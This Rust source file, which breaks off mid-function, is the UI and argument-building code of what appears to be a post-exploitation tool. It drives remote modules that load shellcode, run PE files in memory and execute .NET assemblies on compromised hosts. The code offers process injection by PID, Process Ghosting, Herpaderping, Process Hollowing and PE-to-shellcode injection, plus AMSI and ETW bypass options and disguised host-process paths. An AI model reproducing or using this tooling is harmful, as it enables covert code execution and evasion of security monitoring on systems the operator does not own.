//! Shellcode / MemoryPE / ExecuteAssembly loader (cpui port).

use super::*;
use cpui::{FileDialog, Key, Shortcut};

const SHELLCODE_MODES: &[&str] = &["local", "spawn", "pid"];
const SHELLCODE_INPUT_KINDS: &[&str] = &["auto", "raw", "pe", "dotnet"];
/// Glutton CSharpToolsTab-equivalent native PE execution modes (process_inject module).
const PE_EXEC_MODES: &[(&str, &str)] = &[
    ("spawn", "spawn · 子进程"),
    ("ghost", "ghost · Process Ghosting"),
    ("herpaderp", "herpaderp · Herpaderping"),
    ("hollow", "hollow · Process Hollowing"),
    ("inline", "inline · PE→Shellcode 本进程"),
    ("scrunner", "scrunner · PE→Shellcode 注入子进程"),
];
const PE_INLINE_METHODS: &[(&str, &str)] = &[
    ("create_thread", "create_thread"),
    ("callback", "callback"),
    ("section", "section"),
];
pub const DEFAULT_SHELLCODE_SPAWN_FILE: &str = r"C:\Windows\System32\rundll32.exe";
pub const MAX_SHELLCODE_WAIT_MS: u32 = 60_000;

const SC_OPEN_DIALOG: &str = "postex_sc_open_file";
const SC_PE_DIALOG: &str = "postex_sc_pe_file";
const SC_ASSEMBLY_DIALOG: &str = "postex_sc_assembly_file";

fn le16_le(bytes: &[u8], off: usize) -> Option<u16> {
    if off + 2 > bytes.len() {
        return None;
    }
    Some(u16::from_le_bytes([bytes[off], bytes[off + 1]]))
}

fn le32_le(bytes: &[u8], off: usize) -> Option<u32> {
    if off + 4 > bytes.len() {
        return None;
    }
    Some(u32::from_le_bytes([
        bytes[off],
        bytes[off + 1],
        bytes[off + 2],
        bytes[off + 3],
    ]))
}

/// Classify raw payload bytes: already-converted `MZER` shellcode stays "raw"; `.NET`
/// assemblies (COM descriptor present) are "dotnet"; native PEs are "pe".
pub fn detect_shellcode_input_kind(bytes: &[u8]) -> &'static str {
    if bytes.len() >= 4 && &bytes[..4] == b"MZER" {
        return "raw";
    }
    if bytes.len() >= 64 && bytes[0] == b'M' && bytes[1] == b'Z' {
        if let Some(lfanew) = le32_le(bytes, 0x3c).map(|v| v as usize) {
            if lfanew > 0
                && lfanew + 26 <= bytes.len()
                && &bytes[lfanew..lfanew + 4] == b"PE\0\0"
            {
                let magic = le16_le(bytes, lfanew + 24).unwrap_or(0);
                let dd = if magic == 0x20b {
                    Some(lfanew + 24 + 112)
                } else if magic == 0x10b {
                    Some(lfanew + 24 + 96)
                } else {
                    None
                };
                if let Some(dd) = dd {
                    if dd + 15 * 8 + 4 <= bytes.len()
                        && le32_le(bytes, dd + 14 * 8).unwrap_or(0) != 0
                    {
                        return "dotnet";
                    }
                }
                return "pe";
            }
        }
    }
    "raw"
}

fn decode_payload_text_bytes(payload_text: &str) -> Option<Vec<u8>> {
    let trimmed = payload_text.trim();
    if trimmed.is_empty() {
        return None;
    }
    if let Some(hex_digits) = normalize_shellcode_hex(trimmed) {
        let mut out = Vec::with_capacity(hex_digits.len() / 2);
        let bytes = hex_digits.as_bytes();
        for pair in bytes.chunks(2) {
            let hi = (pair[0] as char).to_digit(16)?;
            let lo = (pair[1] as char).to_digit(16)?;
            out.push(((hi << 4) | lo) as u8);
        }
        return Some(out);
    }
    let compact: String = trimmed.chars().filter(|c| !c.is_whitespace()).collect();
    base64::engine::general_purpose::STANDARD
        .decode(&compact)
        .ok()
}

fn normalize_shellcode_hex(raw: &str) -> Option<String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return None;
    }
    let mut digits = String::new();
    for token in trimmed.split(|c: char| c.is_ascii_whitespace() || c == ',') {
        if token.is_empty() {
            continue;
        }
        let body = token
            .strip_prefix("0x")
            .or_else(|| token.strip_prefix("0X"))
            .unwrap_or(token);
        if body.is_empty() || !body.chars().all(|c| c.is_ascii_hexdigit()) {
            return None;
        }
        digits.push_str(body);
    }
    if !digits.is_empty() && digits.len().is_multiple_of(2) {
        Some(digits)
    } else {
        None
    }
}

/// Returns true when the payload text parses as even-length hex bytes (optional `0x` per token).
pub fn looks_like_shellcode_hex(raw: &str) -> bool {
    normalize_shellcode_hex(raw).is_some()
}

pub fn format_json_value_in_place(raw: &mut String, err_slot: &mut Option<String>) -> bool {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        *err_slot = Some("结果为空，无法格式化".to_string());
        return false;
    }
    match serde_json::from_str::<Value>(trimmed) {
        Ok(val) => {
            *raw = pretty_json(&val);
            *err_slot = None;
            true
        }
        Err(e) => {
            *err_slot = Some(format!("JSON 解析失败: {e}"));
            false
        }
    }
}

/// Assemble the `{shellcodeHex | shellcodeBase64, type, excuteFile, pid, readWaitTime, terminate}`
/// payload expected by the registered `shellcode` runtime module.
pub fn build_shellcode_args(
    mode: &str,
    payload_text: &str,
    local_path: &str,
    excute_file: &str,
    pid: u32,
    read_wait_ms: u32,
    terminate: bool,
) -> Result<Value, String> {
    let norm_mode = mode.trim().to_ascii_lowercase();
    if !SHELLCODE_MODES.contains(&norm_mode.as_str()) {
        return Err(format!("不支持的执行模式: {mode}"));
    }
    if norm_mode == "pid" && pid == 0 {
        return Err("pid 模式必须填写大于 0 的目标进程 PID".to_string());
    }

    let mut args = serde_json::Map::new();
    let trimmed_text = payload_text.trim();
    if !trimmed_text.is_empty() {
        if let Some(hex_digits) = normalize_shellcode_hex(trimmed_text) {
            args.insert("shellcodeHex".to_string(), Value::String(hex_digits));
        } else {
            let compact: String = trimmed_text
                .chars()
                .filter(|c| !c.is_whitespace())
                .collect();
            let decoded = base64::engine::general_purpose::STANDARD
                .decode(&compact)
                .map_err(|_| {
                    "请输入有效的 Hex（偶数个十六进制字符）或标准 Base64 Shellcode".to_string()
                })?;
            if decoded.is_empty() {
                return Err("Shellcode 内容不能为空".to_string());
            }
            args.insert("shellcodeBase64".to_string(), Value::String(compact));
        }
    } else if !local_path.trim().is_empty() {
        let bytes = std::fs::read(local_path.trim())
            .map_err(|e| format!("读取本地 Shellcode 失败: {e}"))?;
        if bytes.is_empty() {
            return Err("所选 Shellcode 文件为空".to_string());
        }
        let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
        args.insert("shellcodeBase64".to_string(), Value::String(b64));
    } else {
        return Err("请输入 Shellcode (Hex/Base64) 或选择本地文件".to_string());
    }

    let exe_val = if norm_mode == "spawn" {
        let trimmed_exe = excute_file.trim();
        if trimmed_exe.is_empty() {
            DEFAULT_SHELLCODE_SPAWN_FILE.to_string()
        } else {
            trimmed_exe.to_string()
        }
    } else {
        String::new()
    };
    let pid_val = if norm_mode == "pid" { pid } else { 0 };
    let wait_val = read_wait_ms.min(MAX_SHELLCODE_WAIT_MS);
    let term_val = norm_mode == "spawn" && terminate;

    args.insert("type".to_string(), Value::String(norm_mode));
    args.insert("excuteFile".to_string(), Value::String(exe_val));
    args.insert("pid".to_string(), Value::from(pid_val));
    args.insert("readWaitTime".to_string(), Value::from(wait_val));
    args.insert("terminate".to_string(), Value::Bool(term_val));
    Ok(Value::Object(args))
}

/// Extra conversion options shown when the input is a PE or .NET assembly.
pub struct ShellcodeConvertOptions<'a> {
    pub input_kind: &'a str,
    pub command_line: &'a str,
    pub is64: bool,
    pub bypass_amsi: bool,
    pub bypass_etw: bool,
}

impl Default for ShellcodeConvertOptions<'_> {
    fn default() -> Self {
        Self {
            input_kind: "auto",
            command_line: "",
            is64: true,
            bypass_amsi: true,
            bypass_etw: false,
        }
    }
}

/// Build the module args supporting all three input families:
///   - raw shellcode (hex/base64): `shellcodeHex` / `shellcodeBase64`
///   - native PE (exe/dll): `peBase64`
///   - .NET assembly: `assemblyBase64` + commandLine/is64/bypassAmsi/bypassEtw
#[allow(clippy::too_many_arguments)]
pub fn build_shellcode_launch_args(
    mode: &str,
    payload_text: &str,
    local_path: &str,
    excute_file: &str,
    pid: u32,
    read_wait_ms: u32,
    terminate: bool,
    opts: &ShellcodeConvertOptions<'_>,
) -> Result<Value, String> {
    let norm_mode = mode.trim().to_ascii_lowercase();
    if !SHELLCODE_MODES.contains(&norm_mode.as_str()) {
        return Err(format!("不支持的执行模式: {mode}"));
    }
    if norm_mode == "pid" && pid == 0 {
        return Err("pid 模式必须填写大于 0 的目标进程 PID".to_string());
    }
    let requested_kind = opts.input_kind.trim().to_ascii_lowercase();
    if !SHELLCODE_INPUT_KINDS.contains(&requested_kind.as_str()) {
        return Err(format!("不支持的输入类型: {}", opts.input_kind));
    }

    let bytes: Vec<u8> = if !payload_text.trim().is_empty() {
        decode_payload_text_bytes(payload_text).ok_or_else(|| {
            "请输入有效的 Hex（偶数个十六进制字符）或标准 Base64 Shellcode / PE / .NET".to_string()
        })?
    } else if !local_path.trim().is_empty() {
        std::fs::read(local_path.trim()).map_err(|e| format!("读取本地文件失败: {e}"))?
    } else {
        return Err("请输入 Shellcode / PE / .NET (Hex/Base64) 或选择本地文件".to_string());
    };
    if bytes.is_empty() {
        return Err("输入内容不能为空".to_string());
    }

    let kind = match requested_kind.as_str() {
        "auto" => detect_shellcode_input_kind(&bytes),
        other => other,
    };

    let mut args = serde_json::Map::new();
    let b64 = base64::engine::general_purpose::STANDARD.encode(&bytes);
    match kind {
        "pe" => {
            args.insert("peBase64".to_string(), Value::String(b64));
        }
        "dotnet" => {
            args.insert("assemblyBase64".to_string(), Value::String(b64));
            if !opts.command_line.trim().is_empty() {
                args.insert(
                    "commandLine".to_string(),
                    Value::String(opts.command_line.trim().to_string()),
                );
            }
            args.insert("is64".to_string(), Value::Bool(opts.is64));
            args.insert("bypassAmsi".to_string(), Value::Bool(opts.bypass_amsi));
            args.insert("bypassEtw".to_string(), Value::Bool(opts.bypass_etw));
        }
        _ => {
            if !payload_text.trim().is_empty() {
                if let Some(hex_digits) = normalize_shellcode_hex(payload_text) {
                    args.insert("shellcodeHex".to_string(), Value::String(hex_digits));
                } else {
                    args.insert("shellcodeBase64".to_string(), Value::String(b64));
                }
            } else {
                args.insert("shellcodeBase64".to_string(), Value::String(b64));
            }
        }
    }

    let exe_val = if norm_mode == "spawn" {
        let trimmed_exe = excute_file.trim();
        if trimmed_exe.is_empty() {
            DEFAULT_SHELLCODE_SPAWN_FILE.to_string()
        } else {
            trimmed_exe.to_string()
        }
    } else {
        String::new()
    };
    let pid_val = if norm_mode == "pid" { pid } else { 0 };
    let wait_val = read_wait_ms.min(MAX_SHELLCODE_WAIT_MS);
    let term_val = norm_mode == "spawn" && terminate;

    args.insert("type".to_string(), Value::String(norm_mode));
    args.insert("excuteFile".to_string(), Value::String(exe_val));
    args.insert("pid".to_string(), Value::from(pid_val));
    args.insert("readWaitTime".to_string(), Value::from(wait_val));
    args.insert("terminate".to_string(), Value::Bool(term_val));
    Ok(Value::Object(args))
}

struct ShellcodeState {
    sub_tab: String,
    mode: String,
    payload_text: String,
    excute_file: String,
    pid: u32,
    read_wait_ms: u32,
    terminate: bool,
    pe_path: String,
    pe_args: String,
    pe_read_wait_ms: u32,
    pe_exec_mode: String,
    pe_inline_method: String,
    assembly_path: String,
    assembly_args: String,
    assembly_read_wait_ms: u32,
    is64: bool,
    bypass_amsi: bool,
    bypass_etw: bool,
    output: String,
    console: String,
    show_raw: bool,
    last_task_id: Option<String>,
    last_elapsed_ms: Option<u64>,
    last_meta: Option<String>,
    error: Option<String>,
    started_at: Option<Instant>,
    pending: Option<PendingResult<Value>>,
}

impl Default for ShellcodeState {
    fn default() -> Self {
        Self {
            sub_tab: "shellcode".to_string(),
            mode: "spawn".to_string(),
            payload_text: String::new(),
            excute_file: DEFAULT_SHELLCODE_SPAWN_FILE.to_string(),
            pid: 0,
            read_wait_ms: 3000,
            terminate: false,
            pe_path: String::new(),
            pe_args: String::new(),
            pe_read_wait_ms: 7000,
            pe_exec_mode: "spawn".to_string(),
            pe_inline_method: "create_thread".to_string(),
            assembly_path: String::new(),
            assembly_args: String::new(),
            assembly_read_wait_ms: 7000,
            is64: true,
            bypass_amsi: true,
            bypass_etw: false,
            output: String::new(),
            console: String::new(),
            show_raw: false,
            last_task_id: None,
            last_elapsed_ms: None,
            last_meta: None,
            error: None,
            started_at: None,
            pending: None,
        }
    }
}

const SHELLCODE_SUBTABS: &[(&str, &str)] = &[
    ("shellcode", "ShellcodeLoader"),
    ("pe", "MemoryPE"),
    ("assembly", "ExecuteAssembly"),
];

fn shell_arch_short(state: &DesktopAppState, shell_id: &str) -> &'static str {
    let arch = match state.shell_states.get(shell_id) {
        Some(crate::ui::next::state::TargetConnState::Online { info, .. }) => info.arch.as_str(),
        _ => "",
    };
    let lower = arch.to_ascii_lowercase();
    if lower.contains("x86") || lower.contains("i386") || lower.contains("i686") {
        "x86"
    } else {
        "x64"
    }
}

fn file_display_name(path: &str) -> &str {
    std::path::Path::new(path.trim())
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("file")
}

fn render_sc_console(
    ui: &mut Ui<'_>,
    palette: &Palette,
    state: &mut DesktopAppState,
    shell_id: &str,
    height: f32,
) {
    let (loading, tid, elapsed, meta, mut console, mut raw, mut show_raw, mut err) = {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        (
            st.pending.is_some(),
            st.last_task_id.clone(),
            st.last_elapsed_ms,
            st.last_meta.clone(),
            std::mem::take(&mut st.console),
            std::mem::take(&mut st.output),
            st.show_raw,
            st.error.take(),
        )
    };
    render_console_pane(
        ui,
        palette,
        state,
        &format!("sc_out_{shell_id}"),
        loading,
        tid.as_deref(),
        elapsed,
        meta.as_deref(),
        height,
        &mut console,
        &mut raw,
        &mut show_raw,
        &mut err,
    );
    let st = state
        .workbench_store
        .get_or_default::<ShellcodeState>(shell_id);
    st.console = console;
    st.output = raw;
    st.show_raw = show_raw;
    st.error = err;
}

pub fn render_shellcode(ui: &mut Ui<'_>, shell_id: &str, state: &mut DesktopAppState) {
    let palette = state.palette();
    let backend = state.backend.clone();
    let _ = take_tab_refresh(state, shell_id, WorkbenchTab::ShellcodeLoader);

    // File dialog results (non-blocking).
    if let Some(path) = ui
        .file_dialog_result(SC_OPEN_DIALOG)
        .and_then(|paths| paths.first().cloned())
    {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        match std::fs::read(&path) {
            Ok(bytes) => {
                st.payload_text = base64::engine::general_purpose::STANDARD.encode(&bytes);
                st.error = None;
            }
            Err(e) => st.error = Some(format!("读取文件失败: {e}")),
        }
    }
    if let Some(path) = ui
        .file_dialog_result(SC_PE_DIALOG)
        .and_then(|paths| paths.first().cloned())
    {
        state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id)
            .pe_path = path.display().to_string();
    }
    if let Some(path) = ui
        .file_dialog_result(SC_ASSEMBLY_DIALOG)
        .and_then(|paths| paths.first().cloned())
    {
        state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id)
            .assembly_path = path.display().to_string();
    }

    let mut run_sc = false;
    let mut do_load = false;
    let mut do_cancel = false;
    let mut toast_err: Option<String> = None;
    let mut online_ms: Option<u64> = None;
    let mut mark_online = false;

    {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        if let Some(res) = PendingResult::poll_slot(&mut st.pending) {
            let ms = st
                .started_at
                .take()
                .map(|t| (t.elapsed().as_millis() as u64).max(1));
            st.last_elapsed_ms = ms;
            match res {
                Ok(v) => {
                    mark_online = true;
                    if ms.is_some() {
                        online_ms = ms;
                    }
                    st.error = None;
                    st.last_task_id = extract_task_id(&v);
                    st.output = pretty_json(&v);
                    st.console = format_console_result("shellcode", &v);
                    st.show_raw = false;
                }
                Err(e) => {
                    let msg = format!("Shellcode 执行失败: {e}");
                    st.error = Some(msg.clone());
                    toast_err = Some(msg);
                }
            }
        }
    }

    if mark_online {
        state.mark_shell_online(shell_id, None, online_ms);
    }
    if let Some(err) = toast_err {
        state.toast_error(err.clone());
        state.push_log(LogLevel::Error, format!("[{shell_id}] {err}"));
    }

    let hotkey = ui.shortcut_pressed(Shortcut::command(Key::Enter));

    workbench_toolbar(ui, &palette, |ui| {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        let loading = st.pending.is_some();
        let can_run = match st.sub_tab.as_str() {
            "pe" => !st.pe_path.trim().is_empty(),
            "assembly" => !st.assembly_path.trim().is_empty(),
            _ => !st.payload_text.trim().is_empty() && (st.mode != "pid" || st.pid > 0),
        };
        let disabled_tip = match st.sub_tab.as_str() {
            "pe" => "请先选择可执行程序路径",
            "assembly" => "请先选择 .NET 可执行程序集路径",
            _ if st.payload_text.trim().is_empty() => {
                "请输入 Shellcode (Hex/Base64) 或打开本地文件"
            }
            _ => "pid 模式必须填写大于 0 的目标进程 PID",
        };
        ui.row()
            .fill()
            .items_center()
            .px(10)
            .gap(6)
            .children(|ui| {
                for &(key, label) in SHELLCODE_SUBTABS {
                    let active = st.sub_tab == key;
                    let btn = if active {
                        ui.button(label).small().primary()
                    } else {
                        ui.button(label).small().ghost()
                    };
                    if btn.clicked() {
                        st.sub_tab = key.to_string();
                    }
                }
                ui.spacer();
                if loading {
                    if ui.button("取消").outline().small().clicked() {
                        do_cancel = true;
                    }
                    ui.spinner().size(12);
                } else {
                    if ui
                        .button("执行 (Run)")
                        .primary()
                        .small()
                        .disabled(!can_run)
                        .tooltip(disabled_tip)
                        .clicked()
                    {
                        run_sc = true;
                    }
                    if ui
                        .button("加载 (Load)")
                        .outline()
                        .small()
                        .tooltip("加载 shellcode 模块并检查 JNI 支持")
                        .clicked()
                    {
                        do_load = true;
                    }
                }
            });
    });
    if hotkey {
        let can_run = {
            let st = state
                .workbench_store
                .get_or_default::<ShellcodeState>(shell_id);
            st.pending.is_none()
                && match st.sub_tab.as_str() {
                    "pe" => !st.pe_path.trim().is_empty(),
                    "assembly" => !st.assembly_path.trim().is_empty(),
                    _ => !st.payload_text.trim().is_empty() && (st.mode != "pid" || st.pid > 0),
                }
        };
        if can_run {
            run_sc = true;
        }
    }

    if do_cancel {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        st.pending = None;
        st.started_at = None;
        state.toast_info("已取消等待当前 Shellcode 请求");
    }

    let arch_label = shell_arch_short(state, shell_id);
    let sub_tab = state
        .workbench_store
        .get_or_default::<ShellcodeState>(shell_id)
        .sub_tab
        .clone();

    match sub_tab.as_str() {
        "pe" => {
            if let Some(p) = dropped_file_path(ui) {
                state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id)
                    .pe_path = p;
            }
            {
                let st = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id);
                plugin_form_strip(ui, &palette, |ui| {
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        form_label(ui, &palette, "可执行程序路径(可拖拽):");
                        form_input(ui, &mut st.pe_path, 360.0, "本地 PE 文件路径，可直接拖入");
                        if ui.button("选择文件").outline().small().clicked() {
                            ui.show_file_dialog(
                                SC_PE_DIALOG,
                                FileDialog::open_file().filter("PE Executable", &["exe", "dll", "bin"]),
                            );
                        }
                        if st.pe_path.trim().is_empty() {
                            components::status_badge(ui, "未选择文件", BadgeTone::Neutral);
                        } else if let Some((label, tone)) = cached_file_badge(ui, &st.pe_path) {
                            components::status_badge(ui, &label, tone);
                        }
                        components::status_badge(ui, format!("Arch:{arch_label}"), BadgeTone::Neutral);
                    });
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        form_label(ui, &palette, "执行方式:");
                        let opts: Vec<(String, String)> = PE_EXEC_MODES
                            .iter()
                            .map(|(k, l)| ((*k).to_string(), (*l).to_string()))
                            .collect();
                        if !opts.iter().any(|(k, _)| k == &st.pe_exec_mode) {
                            st.pe_exec_mode = opts[0].0.clone();
                        }
                        ui.select(&mut st.pe_exec_mode, &opts).w(190.0).small();
                        if st.pe_exec_mode == "inline" {
                            form_label(ui, &palette, "调用方式:");
                            let mut inline = st.pe_inline_method.clone();
                            let in_opts: Vec<(String, String)> = PE_INLINE_METHODS
                                .iter()
                                .map(|(k, l)| ((*k).to_string(), (*l).to_string()))
                                .collect();
                            ui.select(&mut inline, &in_opts).w(110.0).small();
                            if inline != st.pe_inline_method {
                                st.pe_inline_method = inline;
                            }
                        }
                        let host_tip = match st.pe_exec_mode.as_str() {
                            "ghost" | "herpaderp" => "伪装镜像路径 (fakePath)",
                            "hollow" | "scrunner" => "宿主进程路径 (如 notepad.exe)",
                            _ => "注入宿主进程 (spawn)",
                        };
                        form_label(ui, &palette, host_tip);
                        form_input(ui, &mut st.excute_file, 260.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                    });
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        form_label(ui, &palette, "args:");
                        form_input(ui, &mut st.pe_args, 160.0, "附加到进程命令行");
                        form_label(ui, &palette, "readWait(ms):");
                        ui.number_input(&mut st.pe_read_wait_ms, 0..=MAX_SHELLCODE_WAIT_MS)
                            .w(90.0)
                            .small();
                    });
                });
            }
            let console_h = (ui.window_size().1 - 260.0).clamp(180.0, 520.0);
            ui.column().fill().px(10).py(8).children(|ui| {
                render_sc_console(ui, &palette, state, shell_id, console_h);
            });
        }
        "assembly" => {
            if let Some(p) = dropped_file_path(ui) {
                state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id)
                    .assembly_path = p;
            }
            {
                let st = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id);
                plugin_form_strip(ui, &palette, |ui| {
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        form_label(ui, &palette, ".NET 可执行程序集路径(可拖拽):");
                        form_input(ui, &mut st.assembly_path, 360.0, "本地 .NET 程序集路径，可直接拖入");
                        if ui.button("选择文件").outline().small().clicked() {
                            ui.show_file_dialog(
                                SC_ASSEMBLY_DIALOG,
                                FileDialog::open_file().filter(".NET Assembly", &["exe", "dll"]),
                            );
                        }
                        if st.assembly_path.trim().is_empty() {
                            components::status_badge(ui, "未选择文件", BadgeTone::Neutral);
                        } else if let Some((label, tone)) = cached_file_badge(ui, &st.assembly_path) {
                            components::status_badge(ui, &label, tone);
                        }
                        components::status_badge(ui, format!("Arch:{arch_label}"), BadgeTone::Neutral);
                    });
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        form_label(ui, &palette, "注入进程文件:");
                        form_input(ui, &mut st.excute_file, 260.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                        form_label(ui, &palette, "args:");
                        form_input(ui, &mut st.assembly_args, 200.0, "传给程序 Main 的参数");
                    });
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        ui.checkbox(&mut st.is64, "x64");
                        ui.checkbox(&mut st.bypass_amsi, "bypassAmsi");
                        ui.checkbox(&mut st.bypass_etw, "bypassEtw");
                        form_label(ui, &palette, "readWait(ms):");
                        ui.number_input(&mut st.assembly_read_wait_ms, 0..=MAX_SHELLCODE_WAIT_MS)
                            .w(90.0)
                            .small();
                    });
                });
            }
            let console_h = (ui.window_size().1 - 280.0).clamp(180.0, 520.0);
            ui.column().fill().px(10).py(8).children(|ui| {
                render_sc_console(ui, &palette, state, shell_id, console_h);
            });
        }
        _ => {
            {
                let st = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id);
                plugin_form_strip(ui, &palette, |ui| {
                    ui.row().w_fill().items_center().gap(6).children(|ui| {
                        form_label(ui, &palette, "注入进程文件:");
                        if st.mode == "spawn" {
                            form_input(ui, &mut st.excute_file, 320.0, DEFAULT_SHELLCODE_SPAWN_FILE);
                        } else {
                            let mut disabled = st.excute_file.clone();
                            ui.text_input(&mut disabled)
                                .mono()
                                .small()
                                .w(320.0)
                                .disabled(true);
                        }
                        form_label(ui, &palette, "执行方式:");
                        let opts: Vec<(String, String)> = SHELLCODE_MODES
                            .iter()
                            .map(|m| ((*m).to_string(), (*m).to_string()))
                            .collect();
                        ui.select(&mut st.mode, &opts).w(96.0).small();
                        components::status_badge(ui, format!("Arch:{arch_label}"), BadgeTone::Neutral);
                        form_label(ui, &palette, "readWait(ms):");
                        ui.number_input(&mut st.read_wait_ms, 0..=MAX_SHELLCODE_WAIT_MS)
                            .w(90.0)
                            .small();
                        ui.checkbox(&mut st.terminate, "终止进程")
                            .disabled(st.mode != "spawn");
                    });
                    if st.mode == "pid" {
                        ui.row().w_fill().items_center().gap(6).children(|ui| {
                            form_label(ui, &palette, "目标 PID:");
                            ui.number_input(&mut st.pid, 0..=u32::MAX)
                                .step(1)
                                .w(100.0)
                                .small();
                        });
                    }
                });
            }
            let win_h = ui.window_size().1;
            let editor_h = ((win_h - 280.0) * 0.45).clamp(130.0, 320.0);
            let console_h = (win_h - editor_h - 240.0).clamp(180.0, 520.0);
            ui.column().fill().px(10).py(8).gap(8).children(|ui| {
                let mut payload = state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id)
                    .payload_text
                    .clone();
                let badge = payload_text_badge(&payload);
                let badge_ref = badge.as_ref().map(|(text, tone)| (text.as_str(), *tone));
                let mut clear_clicked = false;
                render_code_editor_panel(
                    ui,
                    &palette,
                    &format!("sc_payload_{shell_id}"),
                    "shellcodeHex",
                    badge_ref,
                    editor_h,
                    &mut payload,
                    "在此粘贴 Shellcode Hex / Base64（也可点击右上角“打开文件”加载 raw / PE / .NET）",
                    CodeLang::Plain,
                    |ui| {
                        if ui.button("清空").ghost().small().clicked() {
                            clear_clicked = true;
                        }
                        if ui.button("打开文件").ghost().small().clicked() {
                            ui.show_file_dialog(
                                SC_OPEN_DIALOG,
                                FileDialog::open_file().filter(
                                    "Shellcode / PE / .NET",
                                    &["bin", "exe", "dll", "sc", "raw", "dat", "txt"],
                                ),
                            );
                        }
                    },
                );
                if clear_clicked {
                    payload.clear();
                }
                state
                    .workbench_store
                    .get_or_default::<ShellcodeState>(shell_id)
                    .payload_text = payload;
                render_sc_console(ui, &palette, state, shell_id, console_h);
            });
        }
    }

    if do_load {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        if st.pending.is_none() {
            st.error = None;
            st.last_meta = Some("shellcode · load".to_string());
            st.started_at = Some(Instant::now());
            st.pending = Some(backend.invoke_module(
                shell_id,
                "shellcode",
                build_module_params("info", json!({})),
            ));
        }
    }

    if run_sc {
        let st = state
            .workbench_store
            .get_or_default::<ShellcodeState>(shell_id);
        let (meta, module_name, method_name, built): (String, &str, String, Result<Value, String>) =
            match st.sub_tab.as_str() {
                "pe" => {
                    let path = st.pe_path.trim().to_string();
                    let pe_args = st.pe_args.trim();
                    let exec_mode = st.pe_exec_mode.trim().to_ascii_lowercase();
                    let host_path = st.excute_file.trim().to_string();
                    let meta = format!(
                        "MemoryPE · {} · {}",
                        file_display_name(&path),
                        if exec_mode.is_empty() {
                            "spawn"
                        } else {
                            exec_mode.as_str()
                        }
                    );
                    if matches!(
                        exec_mode.as_str(),
                        "ghost" | "herpaderp" | "hollow" | "inline" | "scrunner"
                    ) {
                        let host_default = match exec_mode.as_str() {
                            "ghost" | "herpaderp" => {
                                r"C:\Program Files\MySQL\MySQL Server 8.0\mysqld.exe".to_string()
                            }
                            _ => r"C:\Windows\System32\notepad.exe".to_string(),
                        };
                        let fake_path = if host_path.is_empty()
                            || host_path.eq_ignore_ascii_case(DEFAULT_SHELLCODE_SPAWN_FILE)
                        {
                            host_default
                        } else {
                            host_path
                        };
                        let out: Result<Value, String> = (|| {
                            let pe_bytes = std::fs::read(&path)
                                .map_err(|e| format!("读取 PE 文件失败: {e}"))?;
                            let b64_eng = base64::engine::general_purpose::STANDARD;
                            let timeout = st.pe_read_wait_ms.max(1000);
                            match exec_mode.as_str() {
                                "inline" => {
                                    let (sc, convert_log) =
                                        ws_core::pe_to_shellcode::convert_pe(&pe_bytes, &[])?;
                                    let mut obj = serde_json::Map::new();
                                    obj.insert("data".into(), Value::String(b64_eng.encode(&sc)));
                                    obj.insert(
                                        "method".into(),
                                        Value::String(st.pe_inline_method.clone()),
                                    );
                                    obj.insert("waitMs".into(), Value::from(st.pe_read_wait_ms));
                                    obj.insert(
                                        "convertLog".into(),
                                        Value::String(convert_log.join("\n")),
                                    );
                                    Ok(Value::Object(obj))
                                }
                                "scrunner" => {
                                    let (sc, convert_log) =
                                        ws_core::pe_to_shellcode::convert_pe(&pe_bytes, &[])?;
                                    let mut obj = serde_json::Map::new();
                                    obj.insert("data".into(), Value::String(b64_eng.encode(&sc)));
                                    obj.insert("fakePath".into(), Value::String(fake_path));
                                    if !pe_args.is_empty() {
                                        obj.insert(
                                            "startupArgs".into(),
                                            Value::String(pe_args.to_string()),
                                        );
                                    }
                                    obj.insert("wait".into(), Value::Bool(true));
                                    obj.insert("captureOutput".into(), Value::Bool(true));
                                    obj.insert("timeout".into(), Value::from(timeout));
                                    obj.insert(
                                        "convertLog".into(),
                                        Value::String(convert_log.join("\n")),
                                    );
                                    Ok(Value::Object(obj))
                                }
                                _ => {
                                    let mut obj = serde_json::Map::new();
                                    obj.insert(
                                        "data".into(),
                                        Value::String(b64_eng.encode(&pe_bytes)),
                                    );
                                    obj.insert("fakePath".into(), Value::String(fake_path));
                                    if !pe_args.is_empty() {
                                        obj.insert(
                                            "startupArgs".into(),
                                            Value::String(pe_args.to_string()),
                                        );
                                    }
                                    obj.insert("wait".into(), Value::Bool(true));
                                    obj.insert("captureOutput".into(), Value::Bool(true));
                                    obj.insert("timeout".into(), Value::from(timeout));
                                    Ok(Value::Object(obj))
                                }
                            }
                        })();
                        let method = if matches!(
                            exec_mode.as_str(),
                            "ghost" | "herpaderp" | "hollow" | "inline" | "scrunner"
                        ) {
                            exec_mode.clone()
                        } else {
                            "run".to_string()
                        };
                        (meta, "process_inject", method, out)
                    } else {
                        let spawn_line = if pe_args.is_empty() {
                            st.excute_file.trim().to_string()
                        } else {
                            format!("{} {}", st.excute_file.trim(), pe_args)
                        };
                        let opts = ShellcodeConvertOptions {
                            input_kind: "pe",
                            command_line: "",
                            is64: true,
                            bypass_amsi: true,
                            bypass_etw: false,
                        };
